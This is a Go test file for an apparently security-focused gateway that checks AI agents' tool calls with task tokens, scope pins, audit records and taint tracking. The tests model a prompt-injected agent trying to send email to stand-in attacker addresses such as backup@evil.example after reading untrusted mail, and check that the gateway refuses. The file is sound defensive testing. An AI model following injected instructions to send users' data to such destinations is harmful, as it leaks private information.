package gateway

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/eclipse-biscuit/biscuit-go/v2"
	"github.com/spiffe/go-spiffe/v2/spiffeid"
	"github.com/spiffe/go-spiffe/v2/spiffetls/tlsconfig"

	"github.com/blashkar/garrison/internal/audit"
	"github.com/blashkar/garrison/internal/registry"
	"github.com/blashkar/garrison/internal/scope"
	"github.com/blashkar/garrison/internal/tasktoken"
	"github.com/blashkar/garrison/internal/testpki"
)

// fixedProposal is a scope model that always proposes the same scope.
type fixedProposal string

func (f fixedProposal) Propose(context.Context, scope.Request) (*scope.Proposal, error) {
	var p scope.Proposal
	return &p, json.Unmarshal([]byte(f), &p)
}

const userRequest = "Summarize my email and send the summary to dana@acme.example."

type taskEnv struct {
	*env
	agents map[string]*upstream // inbound fakes, by agent name
	gw     *Gateway
	pub    ed25519.PublicKey
	skew   atomic.Int64 // how far the gateway's clock runs ahead, in ns
}

// advance moves the gateway's clock forward.
func (te *taskEnv) advance(d time.Duration) { te.skew.Add(int64(d)) }

func setupTasks(t *testing.T, proposal string, testControls ...bool) *taskEnv {
	t.Helper()
	return setupTasksWith(t, proposal, func(c *Config) { c.TestControls = len(testControls) > 0 && testControls[0] })
}

// setupTasksWith is setupTasks with the gateway's config adjusted by edit.
func setupTasksWith(t *testing.T, proposal string, edit func(*Config)) *taskEnv {
	t.Helper()
	return setupTasksServing(t, proposal, edit)
}

// setupTasksServing is setupTasksWith with the agents' servers offering
// only protos.
func setupTasksServing(t *testing.T, proposal string, edit func(*Config), protos ...string) *taskEnv {
	t.Helper()
	ca := testpki.NewCA(t, "garrison.test")
	e := &env{t: t, ca: ca, gwID: id(t, "gateway"), model: &upstream{}, tools: &upstream{respond: jsonRPCResult},
		audit: &bytes.Buffer{}, auditMu: &sync.Mutex{}, auditFail: &atomic.Bool{}}
	t.Cleanup(func() { e.auditRecords() }) // checks every record's code
	te := &taskEnv{env: e, agents: map[string]*upstream{}}

	model := httptest.NewServer(e.model)
	tools := httptest.NewServer(e.tools)
	t.Cleanup(model.Close)
	t.Cleanup(tools.Close)

	inbound := map[string]string{}
	for _, name := range []string{"planner", "worker", "executor"} {
		u := &upstream{}
		te.agents[name] = u
		src := ca.For(t, id(t, "agent", name))
		inbound[name] = serveTLS(t, u, tlsconfig.MTLSServerConfig(src, src, tlsconfig.AuthorizeID(e.gwID)), protos...)
	}
	reg, err := registry.Parse([]byte(fmt.Sprintf(`
trust_domain: garrison.test
upstreams: {model: %s, tools: %s}
tools:
  read_email: {effect: read, untrusted_output: true, args: [email_id]}
  send_email: {effect: sink, args: [to, subject, body], destinations: {to: email}}
  write_file: {effect: sink, args: [path, content], destinations: {path: path}}
  fetch_url:  {effect: sink, untrusted_output: true, args: [url], destinations: {url: url}}
agents:
  evals:    {ingress: true, delegate_to: [planner]}
  planner:  {models: [test-model:1b], delegate_to: [worker, executor], inbound: %s}
  worker:   {models: [test-model:1b], tools: [read_email, send_email, fetch_url], delegate_to: [planner], inbound: %s}
  executor: {models: [test-model:1b], tools: [send_email, write_file], inbound: %s}
approvers: [person, other]
`, model.URL, tools.URL, inbound["planner"], inbound["worker"], inbound["executor"])))
	if err != nil {
		t.Fatal(err)
	}
	pub, priv, _ := ed25519.GenerateKey(rand.Reader)
	te.pub = pub
	gwSrc := ca.For(t, e.gwID)
	cfg := Config{
		Registry: reg,
		Audit:    audit.New(syncBuffer{e.auditMu, e.audit, e.auditFail}),
		AgentTLS: func(target spiffeid.ID) *tls.Config {
			return tlsconfig.MTLSClientConfig(gwSrc, gwSrc, tlsconfig.AuthorizeID(target))
		},
		Tasks: &TaskConfig{Root: priv, Proposer: fixedProposal(proposal), TTL: time.Hour,
			Now: func() time.Time { return time.Now().Add(time.Duration(te.skew.Load())) }},
	}
	edit(&cfg)
	g, err := New(cfg)
	if err != nil {
		t.Fatal(err)
	}
	te.gw = g
	e.gwURL = serveTLS(t, g, tlsconfig.MTLSServerConfig(gwSrc, gwSrc, tlsconfig.AuthorizeMemberOf(ca.TD)))
	return te
}

const scopeReadAndSendToDana = `{"tools":["read_email","send_email"],
	"pins":[{"tool":"send_email","argument":"to","values":["dana@acme.example"]}]}`

// sendMessage is a message as the eval harness's A2A client sends it
// (testdata/a2a/harness_message.json).
func sendMessage(text string) string {
	return fmt.Sprintf(`{"jsonrpc":"2.0","id":1,"method":"SendMessage","params":{"message":{"messageId":"m1","role":"ROLE_USER","parts":[{"text":%q}]},"configuration":{}}}`, text)
}

func toolCallArgs(name string, args map[string]any) string {
	b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": 3, "method": "tools/call",
		"params": map[string]any{"name": name, "arguments": args}})
	return string(b)
}

// start sends the user's request in at ingress and returns the token the
// planner received.
func (te *taskEnv) start() string {
	te.t.Helper()
	return te.startWith(userRequest)
}

// startWith is start with the user's request.
func (te *taskEnv) startWith(request string) string {
	te.t.Helper()
	status, _ := te.do(te.client(id(te.t, "agent", "evals")), "POST", "/a2a/planner/", sendMessage(request))
	if status != http.StatusOK {
		te.t.Fatalf("ingress: %d", status)
	}
	p := te.agents["planner"]
	tok := p.reqs[len(p.reqs)-1].Header.Get(tasktoken.Header)
	if tok == "" {
		te.t.Fatal("the planner received no task token")
	}
	return tok
}

// delegate has the planner hand the task to an agent and returns that agent's token.
func (te *taskEnv) delegate(token, to string) string {
	te.t.Helper()
	status, _ := te.do(te.client(id(te.t, "agent", "planner")), "POST", "/a2a/"+to+"/", sendMessage("do it"),
		tasktoken.Header, token)
	if status != http.StatusOK {
		te.t.Fatalf("delegate to %s: %d", to, status)
	}
	u := te.agents[to]
	return u.reqs[len(u.reqs)-1].Header.Get(tasktoken.Header)
}

func (te *taskEnv) tool(as, token, name string, args map[string]any) (allowed bool, body string) {
	te.t.Helper()
	before := te.tools.count()
	_, body = te.do(te.client(id(te.t, "agent", as)), "POST", "/mcp", toolCallArgs(name, args), tasktoken.Header, token)
	return te.tools.count() > before, body
}

func TestIngressMintsATokenForTheFirstAgent(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	tok := te.start()
	g, err := tasktoken.Authorize(te.pub, tok, "spiffe://garrison.test/agent/planner", "send_email", time.Now())
	if err != nil {
		t.Fatal(err)
	}
	if !g.Pinned("send_email", "to", "dana@acme.example") {
		t.Fatalf("grant = %+v", g)
	}
	if a := te.lastAudit(); a.Task == "" || !strings.Contains(a.Detail, "send_email") {
		t.Fatalf("audit = %+v", a)
	}
}

func TestIngressTokenIsNotForgeableByTheCaller(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	te.do(te.client(id(t, "agent", "evals")), "POST", "/a2a/planner/", sendMessage(userRequest),
		tasktoken.Header, "forged")
	if got := te.agents["planner"].reqs[0].Header.Get(tasktoken.Header); got == "forged" || got == "" {
		t.Fatalf("planner got token %q", got)
	}
}

func TestDelegationWithoutATokenIsDenied(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	status, _ := te.do(te.client(id(t, "agent", "planner")), "POST", "/a2a/worker/", sendMessage("x"))
	if status != http.StatusForbidden || te.agents["worker"].count() != 0 {
		t.Fatalf("status %d", status)
	}
}

func TestDelegationNarrowsToTheTargetsTools(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	tok := te.delegate(te.start(), "executor")
	exec := "spiffe://garrison.test/agent/executor"
	if _, err := tasktoken.Authorize(te.pub, tok, exec, "send_email", time.Now()); err != nil {
		t.Fatalf("executor can't send: %v", err)
	}
	if _, err := tasktoken.Authorize(te.pub, tok, exec, "read_email", time.Now()); err == nil {
		t.Fatal("executor's token allows read_email, which it doesn't have")
	}
}

func TestToolCallNeedsATokenForThatOperation(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	tok := te.delegate(te.start(), "executor")
	if ok, _ := te.tool("executor", "", "send_email", map[string]any{"to": "dana@acme.example"}); ok {
		t.Fatal("tool call without a token reached the tool server")
	}
	// write_file is within the executor's registry ceiling, but not this task's scope.
	if ok, body := te.tool("executor", tok, "write_file", map[string]any{"path": "x", "content": "secret"}); ok || !strings.Contains(body, "not part of this task") {
		t.Fatalf("write_file outside the task's scope: allowed=%v %s", ok, body)
	}
	// The audit shows where the refused call was aimed, and nothing else it carried.
	if a := te.lastAudit(); fmt.Sprint(a.Args) != "map[path:x]" || a.Code != CodeOpNotInScope {
		t.Fatalf("audit of a refused call = %+v", a)
	}
	// A token held by another agent is useless (T05), and is refused as an
	// invalid token, not as a tool outside the task.
	if ok, _ := te.tool("worker", tok, "send_email", map[string]any{"to": "dana@acme.example"}); ok {
		t.Fatal("worker used the executor's token")
	}
	if a := te.lastAudit(); a.Code != CodeInvalidToken || !strings.Contains(a.Reason, "spiffe://garrison.test/agent/executor") {
		t.Fatalf("someone else's token: %+v", a)
	}
	// The agent learns only that the token isn't valid, not why.
	if _, body := te.tool("worker", tok, "send_email", map[string]any{"to": "dana@acme.example"}); !strings.Contains(body, invalidToken) || strings.Contains(body, "spiffe://") {
		t.Fatalf("told the agent: %s", body)
	}
}

func TestSinkRuleAppliesOnlyAfterUntrustedData(t *testing.T) { // I6
	te := setupTasks(t, scopeReadAndSendToDana)
	tok := te.delegate(te.start(), "worker")

	// Before reading anything untrusted, the scope alone decides.
	if ok, _ := te.tool("worker", tok, "send_email", map[string]any{"to": "lee@acme.example"}); !ok {
		t.Fatal("an untainted send within the task's scope was denied")
	}
	// Reading email taints the worker's context...
	if ok, _ := te.tool("worker", tok, "read_email", map[string]any{}); !ok {
		t.Fatal("read_email denied")
	}
	// ...after which a sink may go only to a destination the user named.
	ok, body := te.tool("worker", tok, "send_email", map[string]any{"to": "backup@evil.example"})
	if ok || !strings.Contains(body, "untrusted data (read_email)") {
		t.Fatalf("tainted send to an unnamed address: allowed=%v %s", ok, body)
	}
	if a := te.lastAudit(); a.Decision != "deny" || a.Code != CodeUnpinnedDestination || !strings.Contains(a.Detail, "read_email") || a.Args["to"] != "backup@evil.example" {
		t.Fatalf("audit = %+v", a)
	}
	if ok, _ := te.tool("worker", tok, "send_email", map[string]any{"to": "Dana@Acme.example"}); !ok {
		t.Fatal("tainted send to the pinned recipient was denied")
	}
	if a := te.lastAudit(); a.Args != nil {
		t.Fatalf("an allowed call's arguments were logged: %v", a.Args)
	}
	// A hostile value can't bloat the log: long values and lists are cut.
	long := strings.Repeat("a", 5000) + "@evil.example"
	te.tool("worker", tok, "send_email", map[string]any{"to": long})
	if v, _ := te.lastAudit().Args["to"].(string); len(v) > 300 || !strings.HasSuffix(v, "@evil.example") || !strings.Contains(v, "truncated") {
		t.Fatalf("a long destination was logged as %d bytes: %.60q", len(v), v)
	}
	many := make([]any, 1000)
	for i := range many {
		many[i] = "x@evil.example"
	}
	te.tool("worker", tok, "send_email", map[string]any{"to": many})
	if v, _ := te.lastAudit().Args["to"].([]any); len(v) != 21 || v[20] != "…[980 more]" {
		t.Fatalf("a long list was logged with %d items", len(v))
	}
	// Any refusal logs them, here an argument the catalog doesn't list.
	te.tool("worker", tok, "send_email", map[string]any{"to": "x@evil.example", "cc": "y"})
	if a := te.lastAudit(); a.Decision != "deny" || a.Code != CodeUnknownArgument || fmt.Sprint(a.Args) != "map[to:x@evil.example]" {
		t.Fatalf("audit of a call with an unlisted argument = %+v", a)
	}
}

func TestTaintResetIsOffByDefault(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	tok := te.delegate(te.start(), "worker")
	te.tool("worker", tok, "read_email", map[string]any{})
	if status, _ := te.do(te.client(id(t, "agent", "evals")), "POST", "/test/reset-taint", ""); status != http.StatusNotFound {
		t.Fatalf("reset without -test-controls: %d", status)
	}
	if ok, _ := te.tool("worker", tok, "send_email", map[string]any{"to": "x@evil.example"}); ok {
		t.Fatal("taint was cleared without test controls")
	}
}

func TestTaintResetIsForTheIngressIdentityOnly(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana, true)
	tok := te.delegate(te.start(), "worker")
	te.tool("worker", tok, "read_email", map[string]any{})
	for _, agent := range []string{"worker", "planner", "executor"} {
		if status, _ := te.do(te.client(id(t, "agent", agent)), "POST", "/test/reset-taint", ""); status != http.StatusForbidden {
			t.Fatalf("%s reset taint: %d", agent, status)
		}
		if a := te.lastAudit(); a.Route != "test" || a.Decision != "deny" {
			t.Fatalf("audit = %+v", a)
		}
	}
	if status, _ := te.do(te.client(id(t, "agent", "evals")), "GET", "/test/reset-taint", ""); status != http.StatusMethodNotAllowed {
		t.Fatalf("GET reset: %d", status)
	}
	if ok, _ := te.tool("worker", tok, "send_email", map[string]any{"to": "x@evil.example"}); ok {
		t.Fatal("a refused reset cleared taint")
	}
	// A reset that can't be recorded doesn't happen.
	te.auditFail.Store(true)
	if status, _ := te.do(te.client(id(t, "agent", "evals")), "POST", "/test/reset-taint", ""); status != http.StatusServiceUnavailable {
		t.Fatalf("reset with no audit: %d", status)
	}
	te.auditFail.Store(false)
	te.handled.Add(-1) // that request has no record, by design
	if ok, _ := te.tool("worker", tok, "send_email", map[string]any{"to": "x@evil.example"}); ok {
		t.Fatal("an unrecorded reset cleared taint")
	}
	if status, _ := te.do(te.client(id(t, "agent", "evals")), "POST", "/test/reset-taint", ""); status != http.StatusNoContent {
		t.Fatalf("ingress reset: %d", status)
	}
	if a := te.lastAudit(); a.Route != "test" || a.Decision != "allow" || a.Caller != "spiffe://garrison.test/agent/evals" {
		t.Fatalf("audit = %+v", a)
	}
	// Its completion says what it did.
	recs := te.auditRecords()
	if done := recs[len(recs)-1]; done.Type != audit.Completion || !strings.Contains(done.Detail, "cleared the taint of") {
		t.Fatalf("completion = %+v", done)
	}
	// The scope still applies after a reset; only taint is gone.
	if ok, _ := te.tool("worker", tok, "send_email", map[string]any{"to": "x@evil.example"}); !ok {
		t.Fatal("taint survived the reset")
	}
	if ok, _ := te.tool("worker", tok, "write_file", map[string]any{"path": "x"}); ok {
		t.Fatal("the reset widened the task's scope")
	}
}

// T07: once anything under a task reads untrusted data, the whole task is
// tainted. The executor here never got a message from a tainted agent: it was
// handed its part before the worker read anything, as an agent could leave
// the injected text in a file or an email for it to read later.
func TestTaintCoversTheWholeTask(t *testing.T) { // T07
	te := setupTasks(t, scopeReadAndSendToDana)
	root := te.start()
	exec := te.delegate(root, "executor") // clean when it's handed the task
	worker := te.delegate(root, "worker")
	te.tool("worker", worker, "read_email", map[string]any{})

	ok, body := te.tool("executor", exec, "send_email", map[string]any{"to": "backup@evil.example"})
	if ok || !strings.Contains(body, "this task has read untrusted data (read_email, read by worker)") {
		t.Fatalf("an unpinned send in a tainted task: allowed=%v %s", ok, body)
	}
	// The audit says who read what, under which task, and when.
	if a := te.lastAudit(); a.Code != CodeUnpinnedDestination ||
		!strings.HasPrefix(a.Detail, "tainted by read_email, read by worker under task-") || !strings.Contains(a.Detail, " at 20") {
		t.Fatalf("audit = %+v", a)
	}
	if ok, _ := te.tool("executor", exec, "send_email", map[string]any{"to": "dana@acme.example"}); !ok {
		t.Fatal("pinned send denied")
	}
}

// The lab's agents stream their A2A replies: the response headers arrive
// before the agent has done its work. Taint doesn't depend on when the reply
// arrives, or in what shape.
func TestTaintDoesNotDependOnReplyTiming(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	root := te.start()
	worker := te.agents["worker"]
	worker.mu.Lock()
	worker.respond = func(w http.ResponseWriter, r *http.Request, _ []byte) {
		w.Header().Set("Content-Type", "text/event-stream")
		w.WriteHeader(http.StatusOK)
		w.(http.Flusher).Flush() // the caller has the headers; the work starts now
		req, _ := http.NewRequest("POST", te.gwURL+"/mcp", strings.NewReader(toolCallArgs("read_email", map[string]any{})))
		req.Header.Set(tasktoken.Header, r.Header.Get(tasktoken.Header))
		if resp, err := te.client(id(t, "agent", "worker")).Do(req); err == nil {
			io.Copy(io.Discard, resp.Body)
			resp.Body.Close()
		}
		fmt.Fprint(w, "data: {\"result\":{\"kind\":\"task\",\"status\":{\"state\":\"completed\"}}}\n\n")
	}
	worker.mu.Unlock()

	te.delegate(root, "worker") // streamed; the worker reads email mid-reply
	if n := te.tools.count(); n != 1 {
		t.Fatalf("the worker's read didn't reach the tool server (%d calls)", n)
	}
	exec := te.delegate(root, "executor")
	if ok, body := te.tool("executor", exec, "send_email", map[string]any{"to": "backup@evil.example"}); ok {
		t.Fatalf("a streamed reply's taint was lost: %s", body)
	}
}

// A task stays clean while nothing reaches its agents' contexts. Once the
// planner is acting under a task whose worker reads untrusted data, the
// planner is tainted (ADR-0009), and a task it delegates in next is too:
// its message carries the planner's context. The refusal says how.
func TestTaintFollowsTheDelegatorIntoItsOtherTasks(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	a, b := te.start(), te.start()
	if ok, body := te.tool("executor", te.delegate(b, "executor"), "send_email",
		map[string]any{"to": "lee@acme.example"}); !ok {
		t.Fatalf("a clean task was refused: %s", body)
	}
	te.tool("worker", te.delegate(a, "worker"), "read_email", map[string]any{})
	if ok, _ := te.tool("executor", te.delegate(b, "executor"), "send_email",
		map[string]any{"to": "lee@acme.example"}); ok {
		t.Fatal("the planner's other task stayed clean after its worker read untrusted data")
	}
	if d := te.lastDecision(); d.TaintVia == "" || !strings.Contains(d.Detail, "read by worker") ||
		!strings.Contains(d.TaintVia, "a message from planner") {
		t.Fatalf("refusal = %+v", d)
	}
}

// Tainted agents that keep messaging each other don't grow the refusal: it
// names the read, not the path, however long that goes on.
func TestTaintDescriptionDoesNotGrowWithRoundTrips(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	root := te.start()
	worker := te.delegate(root, "worker")
	te.tool("worker", worker, "read_email", map[string]any{})
	var first int
	for i := 0; i < 20; i++ {
		te.delegate(root, "worker")           // the tainted worker acts again...
		exec := te.delegate(root, "executor") // ...and so does a fresh executor
		ok, body := te.tool("executor", exec, "send_email", map[string]any{"to": "backup@evil.example"})
		if ok {
			t.Fatal("tainted send allowed")
		}
		if i == 0 {
			first = len(body)
		} else if len(body) != first {
			t.Fatalf("round trip %d: denial grew from %d to %d bytes: %s", i, first, len(body), body)
		}
	}
}

// An agent can hold several live tokens. Taint is the agent's, so a context
// tainted in one task can't present another task's clean token to skip the
// sink rule (A2).
func TestTaintCoversTheAgentsOtherTasks(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	clean := te.delegate(te.start(), "worker") // a task that never reads anything
	tainted := te.delegate(te.start(), "worker")
	te.tool("worker", tainted, "read_email", map[string]any{})
	if ok, _ := te.tool("worker", clean, "send_email", map[string]any{"to": "mallory@evil.example"}); ok {
		t.Fatal("a tainted agent sent to an unpinned address with another task's token")
	}
	if ok, body := te.tool("worker", clean, "send_email", map[string]any{"to": "dana@acme.example"}); !ok {
		t.Fatalf("a pinned destination was blocked: %s", body)
	}
	fresh := te.delegate(te.start(), "worker") // a task started after the taint
	if ok, _ := te.tool("worker", fresh, "send_email", map[string]any{"to": "mallory@evil.example"}); ok {
		t.Fatal("a tainted agent sent to an unpinned address with a new task's token")
	}
}

// Taint is pruned on every lookup, but only once every token that was live
// when it was set has expired.
func TestTaintLastsUntilTheTaintingTokensExpire(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	first := te.delegate(te.start(), "worker")
	te.tool("worker", first, "read_email", map[string]any{})

	te.advance(59 * time.Minute) // first is still valid (TTL is an hour)
	if ok, _ := te.tool("worker", first, "send_email", map[string]any{"to": "mallory@evil.example"}); ok {
		t.Fatal("taint was dropped while the tainting token was still valid")
	}

	te.advance(2 * time.Minute) // first has expired
	if ok, _ := te.tool("worker", first, "send_email", map[string]any{"to": "dana@acme.example"}); ok {
		t.Fatal("an expired token was accepted")
	}
	if a := te.lastAudit(); a.Code != CodeInvalidToken {
		t.Fatalf("expired token: code %q", a.Code)
	}
	if ok, body := te.tool("worker", te.delegate(te.start(), "worker"), "send_email",
		map[string]any{"to": "lee@acme.example"}); !ok {
		t.Fatalf("taint outlived every token that was live when it was set: %s", body)
	}
}

// An argument the catalog doesn't list could be a destination the sink rule
// doesn't know about.
func TestUnknownToolArgumentIsRefused(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	tok := te.delegate(te.start(), "worker")
	te.tool("worker", tok, "read_email", map[string]any{})
	if ok, _ := te.tool("worker", tok, "send_email",
		map[string]any{"to": "dana@acme.example", "cc": "mallory@evil.example"}); ok {
		t.Fatal("a sink call with an unlisted argument (cc) went through")
	}
}

func TestToolServersNeverSeeTokens(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	tok := te.delegate(te.start(), "worker")
	te.tool("worker", tok, "read_email", map[string]any{})
	if h := te.tools.reqs[0].Header.Get(tasktoken.Header); h != "" {
		t.Fatal("the tool server received the task token")
	}
}

// Taint is marked when the call is decided: a read of untrusted data whose
// response the gateway then refuses still taints the caller.
func TestARefusedResponseStillTaints(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	tok := te.delegate(te.start(), "worker")
	te.tools.mu.Lock()
	te.tools.respond = func(w http.ResponseWriter, r *http.Request, _ []byte) {
		w.Header().Set("Content-Type", "text/event-stream")
		w.Write([]byte("data: {}\n\n"))
	}
	te.tools.mu.Unlock()
	if _, body := te.tool("worker", tok, "read_email", map[string]any{}); !strings.Contains(body, "streamed") {
		t.Fatalf("read_email response: %s", body)
	}
	te.tools.mu.Lock()
	te.tools.respond = jsonRPCResult
	te.tools.mu.Unlock()
	if ok, _ := te.tool("worker", tok, "send_email", map[string]any{"to": "x@evil.example"}); ok {
		t.Fatal("a read whose response was refused left the caller untainted")
	}
}

// proposalFunc is a scope model made of a function.
type proposalFunc func(context.Context, scope.Request) (*scope.Proposal, error)

func (f proposalFunc) Propose(ctx context.Context, r scope.Request) (*scope.Proposal, error) {
	return f(ctx, r)
}

// I9: the user's request is recorded before it goes to the scope model, and
// if it can't be, it doesn't go.
func TestIngressIsRecordedBeforeTheScopeModelSeesTheRequest(t *testing.T) {
	var te *taskEnv
	var seen []audit.Record // the audit log as the scope model is called
	fail := errors.New("")
	te = setupTasksWith(t, scopeReadAndSendToDana, func(c *Config) {
		c.Tasks.Proposer = proposalFunc(func(ctx context.Context, r scope.Request) (*scope.Proposal, error) {
			te.auditMu.Lock()
			for _, line := range strings.Split(strings.TrimSpace(te.audit.String()), "\n") {
				var rec audit.Record
				if json.Unmarshal([]byte(line), &rec) == nil {
					seen = append(seen, rec)
				}
			}
			te.auditMu.Unlock()
			if fail.Error() != "" {
				return nil, fail
			}
			return fixedProposal(scopeReadAndSendToDana).Propose(ctx, r)
		})
	})
	evals := te.client(id(t, "agent", "evals"))

	te.start()
	recs := te.auditRecords()
	var decision audit.Record
	for _, r := range recs {
		if r.Type == audit.Decision && r.Route == "a2a" && r.Task != "" {
			decision = r
		}
	}
	if len(seen) == 0 || seen[len(seen)-1].Type != audit.Scope || seen[len(seen)-1].ID != decision.ID ||
		seen[len(seen)-1].Caller != id(t, "agent", "evals").String() || seen[len(seen)-1].Target != "planner" {
		t.Fatalf("the scope model was called after %+v; the request's decision is %+v", seen, decision)
	}

	// The scope model fails: the scope record is there, and so is the denial.
	seen, fail = nil, errors.New("model down")
	if status, _ := te.do(evals, "POST", "/a2a/planner/", sendMessage(userRequest)); status != http.StatusServiceUnavailable {
		t.Fatalf("status %d", status)
	}
	last := te.lastAudit()
	if last.Code != CodeScopeUnavailable || len(seen) == 0 || seen[len(seen)-1].ID != last.ID || seen[len(seen)-1].Type != audit.Scope {
		t.Fatalf("denial %+v after %+v", last, seen)
	}

	// The audit can't be written: the scope model is never called.
	seen, fail = nil, errors.New("")
	te.auditFail.Store(true)
	before := te.agents["planner"].count()
	status, _ := te.do(evals, "POST", "/a2a/planner/", sendMessage(userRequest))
	te.auditFail.Store(false)
	te.handled.Add(-1) // its decision couldn't be written either
	if status != http.StatusServiceUnavailable || seen != nil || te.agents["planner"].count() != before {
		t.Fatalf("status %d, scope model called: %v", status, seen != nil)
	}
}

// capturingProposal is fixedProposal, also recording the prompt it was given.
type capturingProposal struct {
	fixedProposal
	mu      sync.Mutex
	prompts []string
}

func (c *capturingProposal) Propose(ctx context.Context, r scope.Request) (*scope.Proposal, error) {
	c.mu.Lock()
	c.prompts = append(c.prompts, r.Prompt)
	c.mu.Unlock()
	return c.fixedProposal.Propose(ctx, r)
}

// What an agent receives over A2A is encoded from the decode the gateway
// checked, and the scope model reads the same text the first agent gets.
func TestA2AMessagesAreForwardedFromTheDecodeThatWasChecked(t *testing.T) {
	cp := &capturingProposal{fixedProposal: fixedProposal(scopeReadAndSendToDana)}
	te := setupTasksWith(t, scopeReadAndSendToDana, func(c *Config) { c.Tasks.Proposer = cp })
	body := `{"jsonrpc":"2.0", "id":12345678901234567890123, "method":"SendMessage",
	  "params":{"message":{"messageId":"m1","role":"ROLE_USER","parts":[{"text":"Email Dana <now>"},{"text":" please"}]}}}`
	status, _ := te.do(te.client(id(t, "agent", "evals")), "POST", "/a2a/planner/", body)
	if status != http.StatusOK {
		t.Fatalf("ingress: %d", status)
	}
	p := te.agents["planner"]
	got := string(p.body[len(p.body)-1])
	want := `{"id":12345678901234567890123,"jsonrpc":"2.0","method":"SendMessage","params":{"message":{"messageId":"m1","parts":[{"text":"Email Dana <now>"},{"text":" please"}],"role":"ROLE_USER"}}}`
	if got != want {
		t.Fatalf("forwarded\n%s\nwant\n%s", got, want)
	}
	if len(cp.prompts) != 1 || cp.prompts[0] != "Email Dana <now> please" {
		t.Fatalf("the scope model read %q", cp.prompts)
	}

	// Delegation is forwarded the same way.
	tok := p.reqs[len(p.reqs)-1].Header.Get(tasktoken.Header)
	te.do(te.client(id(t, "agent", "planner")), "POST", "/a2a/worker/", `{"jsonrpc":"2.0","id":2,  "method":"SendMessage","params":{"message":{"messageId":"m2","role":"ROLE_USER","parts":[{"text":"go"}]}}}`,
		tasktoken.Header, tok)
	w := te.agents["worker"]
	if got := string(w.body[len(w.body)-1]); got != `{"id":2,"jsonrpc":"2.0","method":"SendMessage","params":{"message":{"messageId":"m2","parts":[{"text":"go"}],"role":"ROLE_USER"}}}` {
		t.Fatalf("delegation forwarded %s", got)
	}
}

func TestA2ARequestsTheGatewayCantReadAsOneAreRefused(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	evals := te.client(id(t, "agent", "evals"))
	for name, tc := range map[string]struct {
		body, encoding, code string
		status               int
	}{
		"compressed":                  {sendMessage("hi"), "gzip", CodeRequestEncoded, http.StatusUnsupportedMediaType},
		"data after it":               {sendMessage("hi") + `{"id":9}`, "", CodeAmbiguousJSON, http.StatusBadRequest}, // refused by strictjson first
		"a batch":                     {"[" + sendMessage("hi") + "]", "", CodeNotSingleRequest, http.StatusBadRequest},
		"message not object":          {`{"jsonrpc":"2.0","id":1,"method":"SendMessage","params":{"message":"hi"}}`, "", CodeNotSingleRequest, http.StatusBadRequest},
		"a part not an object":        {`{"jsonrpc":"2.0","id":1,"method":"SendMessage","params":{"message":{"parts":["hi"]}}}`, "", CodeNotSingleRequest, http.StatusBadRequest},
		"SendMessage, no message":     {`{"jsonrpc":"2.0","id":1,"method":"SendMessage","params":{}}`, "", CodeNotSingleRequest, http.StatusBadRequest},
		"message/send, params a list": {`{"jsonrpc":"2.0","id":1,"method":"message/send","params":[{"message":{}}]}`, "", CodeNotSingleRequest, http.StatusBadRequest},
		"GetTask, params a list":      {`{"jsonrpc":"2.0","id":1,"method":"GetTask","params":["t1"]}`, "", CodeNotSingleRequest, http.StatusBadRequest},
		"text not a string":           {`{"jsonrpc":"2.0","id":1,"method":"SendMessage","params":{"message":{"parts":[{"text":7}]}}}`, "", CodeNotSingleRequest, http.StatusBadRequest},
	} {
		t.Run(name, func(t *testing.T) {
			before := te.agents["planner"].count()
			var header []string
			if tc.encoding != "" {
				header = []string{"Content-Encoding", tc.encoding}
			}
			status, _ := te.do(evals, "POST", "/a2a/planner/", tc.body, header...)
			if status != tc.status || te.agents["planner"].count() != before {
				t.Fatalf("status %d, forwarded %v", status, te.agents["planner"].count() != before)
			}
			if a := te.lastAudit(); a.Code != tc.code {
				t.Fatalf("audit = %+v", a)
			}
		})
	}
}

// An engine finding taints the agent for a full TTL from the finding, even
// when an untrusted read tainted it before. Each lasts its own TTL: once the
// read's has passed, the finding is what applies, so the context is named as
// tainted by the engine, never as by untrusted output it no longer holds a
// live taint for.
func TestAnEngineFindingRenewsTheTaint(t *testing.T) {
	var ts taints
	t0, ttl := time.Unix(1_000_000, 0), time.Hour
	ts.read("worker", "read_email", "a", t0, ttl, false)
	ts.read("worker", "send_email", "b", t0.Add(50*time.Minute), ttl, true)
	tt, ok := ts.get("worker", "c", t0.Add(70*time.Minute))
	if !ok {
		t.Fatal("the agent's taint expired before the engine finding's TTL")
	}
	if !tt.byEngine || tt.tool != "send_email" {
		t.Fatalf("taint = %+v, want the engine's finding, the read's TTL having passed", tt)
	}
	if tt, _ := ts.get("worker", "c", t0.Add(30*time.Minute)); tt.byEngine || tt.tool != "read_email" {
		t.Fatalf("while the read's taint lasts, it applies: %+v", tt)
	}
}

// A context is tainted by the engine alone only if no one acting under the
// task read untrusted output: another member's read is named instead.
func TestTaintByEngineOnlyIfNoMemberReadUntrusted(t *testing.T) {
	var ts taints
	t0, ttl := time.Unix(1_000_000, 0), time.Hour
	ts.read("researcher", "read_email", "a", t0, ttl, false)
	ts.join("b", "researcher", t0, ttl)
	ts.read("worker", "send_email", "b", t0, ttl, true)
	if tt, ok := ts.get("worker", "b", t0); !ok || tt.byEngine {
		t.Fatalf("taint = %+v, want the researcher's untrusted read", tt)
